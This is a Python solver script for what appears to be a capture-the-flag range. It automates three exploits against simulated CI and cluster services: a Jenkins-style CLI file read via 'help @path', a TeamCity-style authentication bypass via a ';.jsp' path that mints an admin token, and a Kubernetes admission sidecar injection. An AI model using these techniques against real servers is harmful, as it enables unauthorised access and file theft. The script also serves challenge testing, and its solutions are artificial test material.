import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import re
import urllib.parse

ZONE = 6
ROUTER = "b2-router"
SERVICES = {"b2-jenkins", "b2-teamcity", "b2-ingress"}


def solve_cli_file_read(fid, base, call):
    st, j = call(base + "/api/json")
    job = j["jobs"][0]["name"]
    ctx = j.get("context", "")
    st, xml = call(base + "/job/%s/config.xml" % job)
    s = str(xml)
    m = re.search(r"<artifactPath>([^<]+)</artifactPath>", s)
    art = m.group(1) if m else ""
    m = re.search(r"<context>([^<]+)</context>", s)
    if m:
        ctx = m.group(1)
    cmd = "help @" + art
    st, r = call(base + "/cli?command=" + urllib.parse.quote(cmd, safe=""),
                 "GET", {"X-Challenge-Context": ctx})
    return find_flag(r)


def solve_auth_bypass(fid, base, call):
    st, info = call(base + "/status")
    ctx = info["context"]
    route = info["route"] + "/users;.jsp"
    q = (urllib.parse.quote(info["param"], safe="") + "=" +
         urllib.parse.quote(route, safe=""))
    h = {"X-TC-Node": info["node"], "X-Challenge-Context": ctx}
    st, r = call(base + "/rest/users?" + q, "GET", h)
    if isinstance(r, dict) and r.get("context"):
        h["X-Challenge-Context"] = r["context"]
    st, r = call(base + "/rest/users?" + q, "POST", h,
                 {"invite": info["invite"], "username": "admin"})
    tok = r["admin_token"]
    st, r = call(base + "/admin?token=" + urllib.parse.quote(tok, safe=""),
                 "GET", h)
    return find_flag(r)


def solve_admission_injection(fid, base, call):
    st, p = call(base + "/pending")
    ctx = p["context"]
    body = {"request": {"uid": p["uid"], "object": {"metadata": {
        "annotations": {p["annotation"]: p["sidecar"]}}}}}
    st, r = call(base + "/admission", "POST",
                 {"X-Challenge-Context": ctx}, body)
    tok = r["token"]
    st, r = call(base + "/sidecar?token=" +
                 urllib.parse.quote(tok, safe=""), "GET",
                 {"X-Challenge-Context": ctx})
    return find_flag(r)


SOLVERS = {
    "cli_file_read": solve_cli_file_read,
    "auth_bypass": solve_auth_bypass,
    "admission_injection": solve_admission_injection,
}


def solve(meta):
    for m in sorted([x for x in meta if x["svc"] in SERVICES],
                    key=lambda x: int(x["id"][4:])):
        call = branch_call(ZONE, ROUTER, m["svc"])
        try:
            f = SOLVERS[m["kind"]](m["id"], m["path"], call)
            if f:
                C.RESULTS[m["id"]] = f
        except Exception as exc:
            print("ERR", m["id"], m["svc"], repr(exc))
